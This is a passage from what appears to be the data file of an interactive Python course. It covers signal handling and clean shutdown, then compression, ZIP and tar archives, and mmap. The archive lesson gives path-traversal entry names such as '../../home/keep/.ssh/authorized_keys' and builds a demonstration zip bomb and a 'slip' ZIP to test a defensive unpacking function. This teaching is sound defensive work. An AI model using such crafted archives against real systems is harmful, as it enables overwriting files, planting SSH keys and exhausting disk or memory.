      f: [["prog","mem","bad","waits for itself"]], note: "signal.signal(signal.SIGTERM, lambda *_: stop.set())", m: ["handler wants a lock the main thread holds","waits for itself","deadlock when stopping"] },
    { tag: "SOLUTION", n: "Clean shutdown", h: "What happens between SIGTERM and the end?", 
      p: ["Four steps, always in this order. One: accept nothing new. A web server closes its door, a worker fetches no more jobs. Two: finish what has been begun, but with a time limit. Three: give back or note what cannot be finished: put the job back into the queue, delete the temporary file. Four: close connections, empty the log, release locks, and end with the right number. All this belongs into `finally` and `with`, then it also works after an exception.",
          "The time limit is important, since the outside world has one too. If you are not ready in time, `SIGKILL` comes, and then steps three and four are missing. So take less than you are given: with 30 seconds, plan 20 for finishing. And think of the impatient: a second Ctrl+C should end at once. In the handler that is one line, after the first signal set the default action again, `signal.signal(signal.SIGINT, signal.SIG_DFL)`. Nobody likes programs that cannot be stopped."],
      c: ["key","Take nothing new, finish with a limit, give back the rest, close. In this order."], on: ["prog"], o: {"mem":{"l":"Clean shutdown","c":["SIGTERM, 30 s until SIGKILL","20 s to finish, 5 s to clean up","nothing lost, nothing double"],"hl":[2]}},
      f: [["prog","mem","good","20 s to finish, 5 s to clean up"]], note: "while not stop.is_set(): job = queue.get(timeout=1); …", m: ["SIGTERM, 30 s until SIGKILL","20 s to finish, 5 s to clean up","nothing lost, nothing double"] },
    { tag: "CASE", n: "In the container", h: "Why does docker stop take ten seconds?", 
      p: ["`docker stop` sends `SIGTERM`, waits ten seconds, and then sends `SIGKILL`. Kubernetes gives 30. If a stop always takes exactly this long, the signal does not arrive or is ignored. Reason one: the process with the number 1 in a container is special. For it Linux carries out no default actions, so without a handler of your own `SIGTERM` simply does nothing. Reason two: in the Dockerfile stands `CMD python -m keep`. Then a shell is number 1, and it does not pass the signal on.",
          "The remedy: write `CMD` as a list, `CMD [\"python\", \"-m\", \"keep\"]`, so that Python itself is number 1, and set a handler. Or start with `docker run --init`; then a tiny program is number 1, which passes on signals and collects dead children. If a start script is necessary, its last line should be `exec python -m keep`. Exit code 137 in the logs means 128 + 9: it was killed hard, either because of this or because the memory was full. 143 is 128 + 15, a `SIGTERM` without a handler."],
      c: ["key","CMD as a list and a handler for SIGTERM. Exactly 10 s means: nobody heard it."], bad: ["os"], o: {"mem":{"l":"In the container","c":["CMD python -m keep","the shell is number 1 and passes nothing on","10 s, then SIGKILL, 137"],"hl":[2]}},
      f: [["os","mem","bad","the shell is number 1 and passes nothing on"]], note: "CMD [\"python\", \"-m\", \"keep\"]", m: ["CMD python -m keep","the shell is number 1 and passes nothing on","10 s, then SIGKILL, 137"], hub: [["docker","processes"]] },
    { tag: "CONCEPT", n: "Exit codes", h: "How does the caller learn whether it worked?", 
      p: ["A program answers with a single number between 0 and 255. 0 is success, everything else is not. Cron, CI, Kubernetes and `subprocess` look only at this number, never at your beautiful log. `sys.exit(3)` gives 3. `sys.exit(\"disk full\")` writes the text to `stderr` and gives 1. `sys.exit()` and `sys.exit(None)` give 0. An uncaught exception gives 1. `argparse` ends with 2 when the arguments are wrong, and I use 2 for wrong settings as well.",
          "The usual shape: `main()` returns the number, and at the bottom stands `sys.exit(main())`. So `main` can be tested without ending the test. That answers the question from the SETUP: `keep` caught every error, logged it, and then ended normally, with 0. A job in which 3 of 4,000 files failed is not a success. Use a number of its own for “finished with gaps”, and document it. After a `SIGTERM` that was handled cleanly 0 is right, somebody wanted it so."],
      c: ["key","The number is the only thing that machines read. Errors that only stand in the log do not exist."], on: ["end"], o: {"mem":{"l":"Exit codes","c":["3 files failed, all errors logged","return 0","the monitoring sees success"],"hl":[2]}},
      f: [["end","mem","good","return 0"]], note: "if __name__ == \"__main__\": sys.exit(main())", m: ["3 files failed, all errors logged","return 0","the monitoring sees success"] },
    { tag: "TRADE-OFF", n: "Clean or crash-proof", h: "Is a good shutdown enough?", 
      p: ["No. `SIGKILL`, a full memory and a power failure ask nobody. So the state must be right even if the program disappears at any point: atomic replacing, transactions, jobs that can be repeated without harm. If that is given, the clean end is a matter of politeness and speed: no half files lying about, no job that waits five minutes until somebody else takes it. Build the first one first. A shutdown that is necessary for correct data is an error.",
          "A good test: kill the program with `kill -9` at random moments, fifty times, and look at whether the state is right after each start. In addition the start should clean up what earlier runs left behind, for instance old `.tmp` files. For the clean end a test starts the program as a child, sends `SIGTERM`, and checks the time, the exit code and the files. Both tests are quickly written and find more than any review."],
      c: ["key","Correct without a clean end, polite with it. Never the other way round."], on: ["end"], o: {"mem":{"l":"Clean or crash-proof","c":["kill -9 at any moment","atomic files, repeatable jobs","the next start goes on"],"hl":[2]}},
      f: [["end","mem","good","atomic files, repeatable jobs"]], note: "p.send_signal(signal.SIGTERM); assert p.wait(timeout=5) == 0", m: ["kill -9 at any moment","atomic files, repeatable jobs","the next start goes on"] },
    { tag: "INTERVIEW", n: "Graceful shutdown", h: "“What does your service do on SIGTERM?”", 
      p: ["Tell the course of events with times. The orchestrator takes the instance out of the traffic and sends `SIGTERM`. The handler only sets a sign. The service takes nothing new, finishes running requests for at most 20 seconds, puts unfinished jobs back, closes the connections to the database, empties the log, and ends with 0. If it takes longer than the 30 seconds, `SIGKILL` follows, and because jobs can be repeated, this too is no loss.",
          "Follow-ups: “Why not do everything in the handler?” It interrupts the main thread anywhere: locks, half-changed data. “Does `finally` run on SIGTERM?” Only if a handler turns it into an exception or a sign. “`sys.exit` or `os._exit`?” The first unwinds the stack, the second is gone at once. “What is 137?” 128 plus 9, killed, often by a lack of memory. “In a thread?” Signals arrive only in the main thread, so it must not be blocked, and the threads look at the same `Event`."],
      c: ["key","Sign, no new work, finish with a limit, close, 0. And repeatable if it was killed."], on: ["prog"], o: {"mem":{"l":"Graceful shutdown","c":["SIGTERM at second 0","finish until 20, close until 25","SIGKILL at 30 finds nobody"],"hl":[2]}},
      f: [["prog","mem","good","finish until 20, close until 25"]], note: "handler → Event → loop → finally → exit code", m: ["SIGTERM at second 0","finish until 20, close until 25","SIGKILL at 30 finds nobody"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["Settings come as texts from the environment, and nobody has checked them before you: read them once, right at the start of the program, convert and check them, and name all errors together. The normal end, uncaught exceptions and Ctrl+C all still execute `finally`, `with` and `atexit`. `SIGTERM` without a handler, `os._exit` and `SIGKILL` do not.",
          "So set a handler which only sets an `Event`, and let the loop stop at a safe place. Take nothing new, finish with a time limit, clean up, end with an honest number. In the container start Python directly, without a shell. And whatever you do, the state must also be right after `kill -9`. One lesson is left in this module: `keep` packs its backups, and archives have their own traps."],
      c: ["key","Set a sign, stop at a safe place, answer with a number. And survive kill -9 all the same."], on: ["prog"], o: {"mem":{"l":"The rules","c":["SIGTERM","Event, finish, clean up","exit code 0 after two seconds"],"hl":[2]}},
      f: [["prog","mem","good","Event, finish, clean up"]], note: "stop = Event(); signal.signal(SIGTERM, lambda *_: stop.set())", m: ["SIGTERM","Event, finish, clean up","exit code 0 after two seconds"],
      table: [["Situation","Do this"],["settings","`load(os.environ)` at the start, all errors at once"],["`SIGTERM`, Ctrl+C","handler sets an `Event`"],["waiting in the loop","`stop.wait(60)` instead of `sleep`"],["container","`CMD [\"python\", …]`, handler, `--init`"],["result","`sys.exit(main())`, 0 only for real success"],["`kill -9`, power","atomic files, repeatable jobs"]] },
  ],
  code: { title: 'PYTHON', name: "settings.py", src: `# Settings: read once, convert, check, and name all problems together
from dataclasses import dataclass, field

class SettingsError(Exception):
    pass

def boolean(text):
    try:
        return {"1": True, "true": True, "yes": True, "0": False, "false": False, "no": False}[text.strip().lower()]
    except KeyError:
        raise ValueError("expected true or false") from None

@dataclass(frozen=True)
class Settings:
    target: str
    workers: int = 4
    dry_run: bool = False
    token: str = field(default="", repr=False)              # never print it

READ = {"target": str, "workers": int, "dry_run": boolean, "token": str}

def load(environ, prefix="KEEP_"):
    problems, values = [], {}
    given = {k.removeprefix(prefix).lower(): v for k, v in environ.items() if k.startswith(prefix)}
    for name, text in given.items():
        if name not in READ:
            problems.append(f"{prefix}{name.upper()}: unknown")
            continue
        try:
            values[name] = READ[name](text)
        except ValueError as e:
            problems.append(f"{prefix}{name.upper()}={text!r}: {e}")
    if "target" not in given:
        problems.append(f"{prefix}TARGET: is missing")
    if problems:
        raise SettingsError("\\n  ".join(["wrong settings:", *problems]))
    return Settings(**values)

print("the classic mistake:", bool("false"))
print(load({"KEEP_TARGET": "/data", "KEEP_DRY_RUN": "false", "KEEP_TOKEN": "s3cret", "HOME": "/root"}))
try:
    load({"KEEP_TAGRET": "/data", "KEEP_WORKERS": "many", "KEEP_DRY_RUN": "perhaps"})
except SettingsError as e:
    print(e)`, out: `the classic mistake: True
Settings(target='/data', workers=4, dry_run=False)
wrong settings:
  KEEP_TAGRET: unknown
  KEEP_WORKERS='many': invalid literal for int() with base 10: 'many'
  KEEP_DRY_RUN='perhaps': expected true or false
  KEEP_TARGET: is missing
` },
  codes: [{ title: 'PYTHON', name: "shutdown.py", local: "signals and child processes", src: `# What is still executed at each kind of end? And a worker that stops cleanly
import signal
import subprocess
import sys
import threading
import time

child = """
import atexit, os, signal, sys
atexit.register(lambda: print("atexit", end=" ", flush=True))
def handler(number, frame):
    sys.exit(0)                      # an exception: the stack is unwound
try:
    print("work", end=" ", flush=True)
    {how}
finally:
    print("finally", end=" ", flush=True)
"""
ways = {"last line": "pass",
        "sys.exit(3)": "sys.exit(3)",
        "exception": "1/0",
        "os._exit(3)": "os._exit(3)",
        "SIGTERM + handler": "signal.signal(signal.SIGTERM, handler); signal.raise_signal(signal.SIGTERM); [0 for _ in range(9)]"}
for name, how in ways.items():
    r = subprocess.run([sys.executable, "-c", child.replace("{how}", how)], capture_output=True, encoding="utf-8")
    print(f"{name:18} -> {r.stdout:24} exit code {r.returncode}")

stop = threading.Event()

def on_signal(number, frame):
    stop.set()                                         # nothing else in here
    signal.signal(number, signal.SIG_DFL)              # a second Ctrl+C ends at once

def worker(jobs):
    done = []
    try:
        while jobs and not stop.is_set():              # take nothing new after the signal
            job = jobs.pop(0)
            done.append(job)                           # … what was begun is finished
            if job == "b.jpg":
                signal.raise_signal(signal.SIGINT)     # Ctrl+C in the middle of the work
    finally:
        print("done:", done, "| given back:", jobs)
    return 0

signal.signal(signal.SIGINT, on_signal)
code = worker(["a.jpg", "b.jpg", "c.jpg", "d.jpg"])
begin = time.monotonic()
stop.wait(60)                                          # a pause that a signal can end
print("the pause of 60 s took less than 1 s:", time.monotonic() - begin < 1, "| exit code", code)`, out: `last line          -> work finally atexit      exit code 0
sys.exit(3)        -> work finally atexit      exit code 3
exception          -> work finally atexit      exit code 1
os._exit(3)        -> work                     exit code 3
SIGTERM + handler  -> work finally atexit      exit code 0
done: ['a.jpg', 'b.jpg'] | given back: ['c.jpg', 'd.jpg']
the pause of 60 s took less than 1 s: True | exit code 0
` }],
  quiz: [["A Python program without a handler gets SIGTERM. What about `finally`?",["It runs, as with Ctrl+C","It does not run, the process ends at once","It runs only in the main thread"],1,"The default action ends the process. Only SIGINT is turned into an exception by Python."],["What belongs in a signal handler?",["Save the state and close the database","Write to the log","Only set a sign, for example an Event"],2,"It interrupts the main thread anywhere, even while that holds a lock."],["`docker stop` always takes exactly 10 seconds. What does that tell you?",["SIGTERM does not reach the program or is ignored","The program is cleaning up","Docker needs that long"],0,"A shell as number 1 or no handler. After 10 s comes SIGKILL, code 137."]],
  cheat: ["Environment: texts, inherited, read at the start; `bool(\"false\")` is `True`; one `load(os.environ)` that checks everything.","`finally` and `atexit`: yes at the last line, `sys.exit`, exception, Ctrl+C; no with `os._exit`, SIGKILL, SIGTERM without a handler.","`sys.exit(x)` is `raise SystemExit(x)`: number → code, text → stderr and 1, None → 0.","Handler: `signal.signal(signal.SIGTERM, lambda *_: stop.set())`, only in the main thread, only a sign.","Loop: `while not stop.is_set()`, pause with `stop.wait(60)`; asyncio: `loop.add_signal_handler`.","Shutdown: nothing new → finish with a limit → give back → close → exit code.","Container: `CMD [\"python\", \"-m\", \"app\"]`; Docker 10 s, Kubernetes 30 s; 137 = SIGKILL, 143 = SIGTERM.","The state must be right even after `kill -9`: atomic files, transactions, repeatable jobs."],
}),
/* == end signals-exit == */
/* == mmap-compression == */
'mmap-compression': lesson({
  min: 30,
  learn: ["Choose a compression by speed, size and spread","Compress and decompress data as a stream","Create ZIP and tar archives and know the difference","Unpack foreign archives without danger","Limit archives that explode when unpacked","Use mmap where jumping in a big file pays off"],
  met: ["Input", "Operation", "Result"],
  boxes: [["data","Data","doc","files, streams"],["comp","Compressor","gear","gzip, zstd, xz"],["arc","Archive","layers","ZIP, tar"],["map","mmap","db","file as memory"]],
  extra: {"mem":{"k":"chips","x":500,"y":300,"w":800,"l":"TRACE","c":[]}},
  steps: [
    { tag: "SETUP", n: "The parcel", h: "What can go wrong with an archive?", 
      p: ["`keep` packs its backups. The first version reads all files into the memory, compresses, and writes: with 50 GB it is over. The second one packs with the best compression there is, and the nightly run now takes nine hours. Then users can upload an archive to restore it. Somebody sends `photos.tar.gz`, 1 MB in size. When unpacking, 900 GB come out of it, and before that a file has landed in `/home/keep/.ssh/authorized_keys`.",
          "An archive looks like a file but is a small program for the one who unpacks: “create this file there, with this content”. Whoever carries it out blindly does what a stranger wants. In this lesson we first look at compression, what it costs and how it works in pieces, then at the two archive formats and their differences, then at the two attacks from the SETUP. At the end comes `mmap`, a way to treat a huge file like memory."],
      c: ["key","A foreign archive decides where files are created and how much comes out. Check both."], bad: ["arc"], o: {"mem":{"l":"The parcel","c":["photos.tar.gz, 1 MB","unpack without checking","900 GB, and a key in .ssh"],"hl":[2]}},
      f: [["arc","mem","bad","unpack without checking"]], note: "../../home/keep/.ssh/authorized_keys   ← a name in the archive", m: ["photos.tar.gz, 1 MB","unpack without checking","900 GB, and a key in .ssh"] },
    { tag: "THEORY", n: "What compression does", h: "Why does a JPEG not get smaller?", 
      p: ["Compression finds repetitions. The first step replaces a passage that has appeared before by a reference: “120 characters, 3,400 back”. The second step gives frequent signs short codes and rare ones long codes. Text, logs, JSON and CSV contain many repetitions and shrink to a fifth or a tenth. What is already compressed, JPEG, MP4, ZIP, or encrypted, looks like chance: no repetitions, nothing to win. It even becomes a few bytes larger.",
          "From this follow two rules for `keep`. Do not compress photos and videos, only store them; that saves hours and loses nothing. And pack small similar files together before compressing: a thousand JSON files of 500 bytes each compressed alone hardly shrink, since no single one contains a repetition of the others. All in one stream shrink to a tiny part. Exactly this is the difference between ZIP and `tar.gz`, we will come to it. And first compress, then encrypt, never the other way round."],
      c: ["key","Compression lives on repetitions. What is compressed or encrypted has none left."], on: ["comp"], o: {"mem":{"l":"What compression does","c":["log 100 MB, photo 100 MB","the same compression","8 MB and 100 MB"],"hl":[2]}},
      f: [["comp","mem","good","the same compression"]], note: "zlib.compress(b\"ab\" * 5000) → a few dozen bytes", m: ["log 100 MB, photo 100 MB","the same compression","8 MB and 100 MB"] },
    { tag: "CONCEPT", n: "Which one", h: "gzip, zstd or xz?", v: "Python 3.14", 
      p: ["`gzip` is understood everywhere, for over thirty years, on every server and in every browser. `zstd` is the modern one: with equal size several times as fast, both ways, or smaller at the same speed. Since Python 3.14 it is in the standard library, `from compression import zstd`; before that you need a package. `xz`, the module `lzma`, makes the smallest files, but needs very long for it, good for something that is packed once and downloaded a million times. `bz2` lies in between and is rarely the best choice today.",
          "Each has levels. With `gzip` 1 to 9, where 9 takes several times as long as 6 and saves perhaps one percent. That was the nine-hour night. Python 3.15 changed the default of `gzip` from 9 to 6 for this reason. My advice: for your own use `zstd` at the normal level, for exchange with others `gzip` at 6. And measure with your own data, since no table on the internet knows your logs."],
      c: ["key","For yourself zstd, for others gzip. The highest level is almost never worth it."], on: ["comp"], o: {"mem":{"l":"Which one","c":["gzip level 9 instead of 6","several times the time","about one percent smaller"],"hl":[2]}},
      f: [["comp","mem","good","several times the time"]], note: "from compression import zstd; zstd.compress(data, level=3)", m: ["gzip level 9 instead of 6","several times the time","about one percent smaller"],
      table: [["Method","Speed","Size","Known everywhere"],["gzip","medium","medium","yes"],["zstd","very fast","small","since 3.14 in Python"],["xz (lzma)","slow","smallest","on Linux"]] },
    { tag: "CONCEPT", n: "In the stream", h: "How do I compress 50 GB with little memory?", 
      p: ["`gzip.compress(data)` needs everything in memory, input and output. For large things `gzip.open(path, \"wb\")` returns a file object that compresses while you write. `shutil.copyfileobj(source, target)` pushes the data through in pieces. That works in both directions and with all methods, `lzma.open`, `bz2.open`, `zstd.open`. In text mode, `gzip.open(p, \"rt\", encoding=\"utf-8\")`, you can go through a compressed log line by line, as if it were not compressed.",
          "Since they are ordinary file objects you can put them on top of each other: `tarfile` writes into `gzip`, this into a file, or directly into the network, without anything being on the disk in between. What does not work is jumping: to read position 40 GB, everything before it has to be decompressed. `seek` in a `gzip` file exists, but it runs from the beginning. Whoever wants to get at single parts compresses in blocks and keeps a list, that is what ZIP does per file and what formats such as Parquet do."],
      c: ["key","gzip.open gives a file object. With copyfileobj the memory stays small, but jumping is expensive."], on: ["data"], o: {"mem":{"l":"In the stream","c":["50 GB dump.sql","copyfileobj into gzip.open(…, \"wb\")","about 3 MB of memory, for any size"],"hl":[2]}},
      f: [["data","mem","good","copyfileobj into gzip.open(…, \"wb\")"]], note: "with open(src, \"rb\") as a, gzip.open(dst, \"wb\", compresslevel=6) as b: shutil.copyfileobj(a, b)", m: ["50 GB dump.sql","copyfileobj into gzip.open(…, \"wb\")","about 3 MB of memory, for any size"] },
    { tag: "CONCEPT", n: "ZIP or tar", h: "What is the difference?", 
      p: ["ZIP compresses each file for itself and puts a directory at the end. So you can take out a single file without reading the rest, list the content quickly, and add something. Windows, macOS, wheels, `.docx` and `.jar` use it. `tar` only puts files one after the other, without compression and without a directory. The compression comes over the whole, hence the double ending `.tar.gz`. Similar files therefore compress much better, but for the last file you have to go through everything.",
          "`tar` in addition keeps what Linux knows: rights, owners, links, times to the second. ZIP knows only a part of it. For a backup of a Linux server `keep` takes `tar` with `zstd`, `tarfile.open(p, \"w:zst\")` since 3.14. For photos that users are to download it takes ZIP with `ZIP_STORED`, uncompressed. Both can be written as a stream; ZIP needs the end for reading, so you cannot unpack it while it is still arriving, `tar` you can."],
      c: ["key","ZIP: single files can be reached. tar: everything in one stream, with the rights of Linux."], on: ["arc"], o: {"mem":{"l":"ZIP or tar","c":["one file out of 10,000","ZIP looks into the directory at the end","tar has to go through everything"],"hl":[2]}},
      f: [["arc","mem","good","ZIP looks into the directory at the end"]], note: "tarfile.open(\"b.tar.gz\", \"w:gz\")   ·   zipfile.ZipFile(\"b.zip\", \"w\", ZIP_DEFLATED)", m: ["one file out of 10,000","ZIP looks into the directory at the end","tar has to go through everything"],
      table: [["Property","ZIP","tar.gz, tar.zst"],["take out one file","at once","read up to it"],["many small similar files","weak","very good"],["rights, links","partly","yes"],["unpack while it arrives","no","yes"]] },
    { tag: "PROBLEM", n: "Names that lead outside", h: "Where does the archive write?", 
      p: ["In an archive stands a name for each file, and nobody prevents `../../.ssh/authorized_keys` or `/etc/cron.d/x`. Whoever unpacks and just joins the names writes outside the target folder. The attack has been known since the nineties and has the name “zip slip”. In `tar` there is a second way: first a link `photos → /etc`, then a file `photos/passwd`. Each name on its own looks harmless. And there are devices, foreign owners, and files with special rights.",
          "`zipfile.extract` removes `..` and leading slashes from the names. `tarfile` believed everything for decades. Since 3.12 there are filters, and since 3.14 `filter=\"data\"` is the default: names and links that lead outside, absolute paths and devices are refused with an exception, dangerous rights removed. As long as your code runs on 3.13 or older, write `filter=\"data\"` every time. And do not rely on it alone: unpack foreign archives into an empty folder of their own, with few rights."],
      c: ["key","tar: always filter=\"data\". It is the default only since Python 3.14."], bad: ["arc"], o: {"mem":{"l":"Names that lead outside","c":["name ../../.ssh/authorized_keys","extractall(filter=\"data\")","OutsideDestinationError"],"hl":[2]}},
      f: [["arc","mem","bad","extractall(filter=\"data\")"]], note: "with tarfile.open(p) as t: t.extractall(target, filter=\"data\")", m: ["name ../../.ssh/authorized_keys","extractall(filter=\"data\")","OutsideDestinationError"] },
    { tag: "PROBLEM", n: "The bomb", h: "Why do 900 GB come out of 1 MB?", 
      p: ["Zeros compress extremely well: with `gzip` up to about 1000 to 1, with `zstd` and `xz` far more. An archive of 1 MB can therefore contain 1 GB, and a clever ZIP, whose entries overlap, or one nested in another, much more. Whoever unpacks it fills the disk, and whoever calls `gzip.decompress(upload)` fills the memory. That is called a decompression bomb. It also hits places nobody thinks of: a web server that accepts requests with `Content-Encoding: gzip`, or a library that opens images.",
          "The size given in the archive, `info.file_size`, is only a claim by the sender. So count along while unpacking: read in pieces, add up, and stop when your limit has been exceeded. Limits for the total size, for the number of files, since ten million empty files are an attack as well, and for the ratio. When reading in memory use `max_length`: `zlib.decompressobj().decompress(data, max_length)` returns at most that much. And do not unpack archives in archives automatically."],
      c: ["warn","Never decompress foreign data without a limit. The stated size is a claim, count yourself."], bad: ["data"], o: {"mem":{"l":"The bomb","c":["1 MB of upload","read in pieces, stop at 100 MB","an error instead of a full disk"],"hl":[2]}},
      f: [["data","mem","bad","read in pieces, stop at 100 MB"]], note: "d = zlib.decompressobj(wbits=31); out = d.decompress(data, max_length=LIMIT)", m: ["1 MB of upload","read in pieces, stop at 100 MB","an error instead of a full disk"] },
    { tag: "CASE", n: "Unpacking uploads", h: "How does keep restore a foreign archive?", 
      p: ["All rules together make one function. First limit the size of the upload itself. Then an empty folder with `TemporaryDirectory`. Go through the entries, and for each one check: is it an ordinary file or a folder? Everything else is refused. Does the path stay below the target, with `resolve` and `is_relative_to`? Is the number of entries within the limit? Then copy the content in pieces and count. If something is wrong, stop everything, the temporary folder disappears with all that has been unpacked.",
          "Only at the end, when everything has been checked, the folder is moved to its place with one `rename`. So there is never a half-unpacked archive. On a server I would in addition start this step as a process of its own with little memory and without a network, since errors in decompressors have existed as well. It sounds like a lot, but it is thirty lines, once. `shutil.unpack_archive(path, target, filter=\"data\")` is enough for archives you have made yourself."],
      c: ["key","Check type, name, number and size, unpack into an empty folder, move at the end."], on: ["arc"], o: {"mem":{"l":"Unpacking uploads","c":["foreign.zip","check each entry and count along","everything or nothing"],"hl":[2]}},
      f: [["arc","mem","good","check each entry and count along"]], note: "for info in z.infolist(): check(info); copy(z.open(info), limit)", m: ["foreign.zip","check each entry and count along","everything or nothing"] },
    { tag: "CONCEPT", n: "Archives that can be repeated", h: "Why is each backup different although nothing changed?", 
      p: ["`keep` wants to notice whether the new archive is the same as yesterday’s, by its hash. It never is. In the `gzip` header stands the time of creation, in `tar` and ZIP the times and owners of the files, and the order of the files depends on the file system. So equal contents result in different bytes. For comparing, for caches and for builds that others are to be able to check, you want the opposite: the same input, the same bytes.",
          "The recipe: sort the names. Set the times to a fixed value, `ZipInfo(name, (2026, 1, 1, 0, 0, 0))`, in `tar` with a function that sets `mtime`, `uid`, `gid` and the names. For `gzip` `mtime=0`; since 3.14 that is the default of `gzip.compress`. One border remains: another version of zlib may compress the same data differently, all of it correct. So for comparing contents across computers better calculate the hash over the uncompressed data."],
      c: ["key","Sort, fix the times, mtime=0. And compare contents, not compressed bytes."], on: ["comp"], o: {"mem":{"l":"Archives that can be repeated","c":["the same files, packed twice","fixed times and order","the same hash"],"hl":[2]}},
      f: [["comp","mem","good","fixed times and order"]], note: "gzip.compress(data, mtime=0)", m: ["the same files, packed twice","fixed times and order","the same hash"] },
    { tag: "THEORY", n: "mmap", h: "How can a file be like memory?", 
      p: ["`mmap.mmap(f.fileno(), 0, access=mmap.ACCESS_READ)` asks the system: “pretend this file lies in my memory”. You get an object that behaves like `bytes`: `m[10:20]`, `m.find(b\"ERROR\")`, `len(m)`. Nothing is read yet. Only when you touch a place does the system fetch the page with 4 KiB around it from the disk, and forgets it again when memory becomes scarce. So a file of 200 GB can be opened on a laptop, in a millisecond.",
          "The second advantage: several processes that open the same file share the pages in memory. Twenty workers with the same model of 5 GB then need 5 GB, not 100. That is why `numpy.memmap`, databases and model files use it. With `ACCESS_WRITE` you change the file directly, and with `ACCESS_COPY` only your own view. An empty file cannot be mapped, that is a `ValueError`. And slicing copies: `m[a:b]` creates `bytes`, only `memoryview(m)` does not."],
      c: ["key","mmap reads only what you touch, and processes share the pages."], on: ["map"], o: {"mem":{"l":"mmap","c":["200 GB file, m[150 * 10**9]","one page of 4 KiB is read","the rest stays on the disk"],"hl":[2]}},
      f: [["map","mem","good","one page of 4 KiB is read"]], note: "with open(p, \"rb\") as f, mmap.mmap(f.fileno(), 0, access=mmap.ACCESS_READ) as m: …", m: ["200 GB file, m[150 * 10**9]","one page of 4 KiB is read","the rest stays on the disk"] },
    { tag: "TRADE-OFF", n: "mmap or read", h: "When is it worth it?", 
      p: ["It is worth it when you jump: a binary search in a sorted file of fixed records, an index, a part of a big matrix. With `seek` and `read` each jump costs two system calls and a copy; with `mmap` a place that is already in memory costs nothing but the access. It is also worth it when many processes read the same thing. It is not worth it when you go through a file once from front to back: `read` in pieces is just as fast there and simpler.",
          "And it has traps. If somebody else shortens the file while you have it mapped, access leads not to an exception but to a crash of the process, `SIGBUS`. An error of the disk shows up in the same way. On network drives you should leave it. On Windows a mapped file can be neither deleted nor replaced. And the access itself can take long at any place without it being visible in the code, which is unpleasant in an event loop. So: for big, unchanging files with jumps, otherwise `read`."],
      c: ["key","Many jumps or many processes: mmap. Once from front to back: read."], on: ["map"], o: {"mem":{"l":"mmap or read","c":["30 jumps in 10 GB of sorted records","mmap and bisect","30 pages read"],"hl":[2]}},
      f: [["map","mem","good","mmap and bisect"]], note: "bisect.bisect_left(range(n), key, key=lambda i: record(m, i))", m: ["30 jumps in 10 GB of sorted records","mmap and bisect","30 pages read"] },
    { tag: "INTERVIEW", n: "Foreign archives", h: "“Users upload ZIP files. What do you look out for?”", 
      p: ["Two attacks and one frame. First the names: `../`, absolute paths, links in `tar`, so check each path after `resolve` or use `filter=\"data\"`. Second the size: the bomb, so limits for bytes, number and ratio, counted while unpacking, since the stated size is a claim. The frame: an empty temporary folder, all or nothing, a process with few rights. And afterwards the content is still foreign: do not execute it, do not trust endings, do not deliver it under your own domain.",
          "Follow-ups: “ZIP or tar.gz?” Single access or small size and Linux rights. “gzip or zstd?” Spread against speed. “Why does the archive of photos not shrink?” Already compressed. “How do you compress 100 GB?” As a stream, `copyfileobj`. “What does `mmap` do?” The file appears in the address space, pages are loaded when touched, and processes share them. If you say that the default of `tarfile` changed only in 3.14, you show that you have really dealt with it."],
      c: ["key","Names, size, frame. And count yourself instead of believing the header."], on: ["arc"], o: {"mem":{"l":"Foreign archives","c":["“ZIP upload?”","paths, bomb, all or nothing","thirty lines, once"],"hl":[2]}},
      f: [["arc","mem","good","paths, bomb, all or nothing"]], note: "extractall(target, filter=\"data\")   # default only since 3.14", m: ["“ZIP upload?”","paths, bomb, all or nothing","thirty lines, once"] },
    { tag: "RECAP", n: "The rules", h: "What do you take along?", 
      p: ["Compression finds repetitions: text and logs shrink, photos and videos do not, so for those it is enough to store them. `zstd` for yourself, `gzip` for the rest of the world, `xz` for what is downloaded very often. Work as a stream, `gzip.open` and `copyfileobj`. ZIP gives access to single files, `tar` packs everything together and keeps the rights.",
          "A foreign archive is a list of orders from a stranger: check names, count bytes, unpack into an empty folder and move at the end. `mmap` turns a file into memory and is worth it for jumps and shared data. With that `keep` is finished: it reads and writes safely, finds its files, replaces atomically, calls others, says goodbye properly, and packs. The next module looks at what is inside the files: JSON, CSV, and why you should never open a foreign pickle."],
      c: ["key","Compress as a stream, check foreign archives, map only what you jump in."], on: ["data"], o: {"mem":{"l":"The rules","c":["keep, six lessons","files, paths, replace, start, stop, pack","a tool you can trust"],"hl":[2]}},
      f: [["data","mem","good","files, paths, replace, start, stop, pack"]], note: "tar + zstd for the backup, ZIP_STORED for photos, filter=\"data\" for everything foreign", m: ["keep, six lessons","files, paths, replace, start, stop, pack","a tool you can trust"],
      table: [["Situation","Do this"],["logs, dumps for yourself","`zstd`, normal level"],["exchange with others","`gzip`, level 6"],["photos, videos","only store"],["foreign tar","`extractall(d, filter=\"data\")`, limits"],["foreign gzip","`max_length`, count along"],["jumps in a huge file","`mmap`"]] },
  ],
  code: { title: 'PYTHON', name: "unpack.py", src: `# Unpack a foreign ZIP: names, types, number and size are checked, all or nothing
import gzip
import io
import shutil
import tarfile
import tempfile
import zipfile
import zlib
from pathlib import Path

class Refused(Exception):
    pass

def unpack(data, target, *, max_bytes=1_000_000, max_files=100):
    target, total = Path(target), 0
    with tempfile.TemporaryDirectory(dir=target.parent) as tmp, zipfile.ZipFile(io.BytesIO(data)) as z:
        root = (Path(tmp) / "new").resolve()
        root.mkdir()
        if len(z.infolist()) > max_files:
            raise Refused("too many files")
        for info in z.infolist():
            path = (root / info.filename.replace("\\\\", "/")).resolve()
            if not path.is_relative_to(root):
                raise Refused(f"leads outside: {info.filename}")
            if info.is_dir():
                path.mkdir(parents=True, exist_ok=True)
                continue
            path.parent.mkdir(parents=True, exist_ok=True)
            with z.open(info) as src, open(path, "xb") as dst:
                while chunk := src.read(65536):
                    total += len(chunk)                    # count, do not believe info.file_size
                    if total > max_bytes:
                        raise Refused(f"more than {max_bytes} bytes")
                    dst.write(chunk)
        root.rename(target)                                # only now it becomes visible
    return sorted(p.relative_to(target).as_posix() for p in target.rglob("*") if p.is_file())

def make_zip(files):
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as z:
        for name, content in files.items():
            z.writestr(name, content)
    return out.getvalue()

base = Path(tempfile.mkdtemp())
bomb = make_zip({"zeros.bin": bytes(50_000_000)})
print("bomb smaller than 100 KB:", len(bomb) < 100_000)
for name, data in {"good": make_zip({"a.txt": "hello", "photos/sea.jpg": b"\\xff\\xd8"}),
                   "slip": make_zip({"a.txt": "hello", "../../.ssh/authorized_keys": "my key"}),
                   "bomb": bomb,
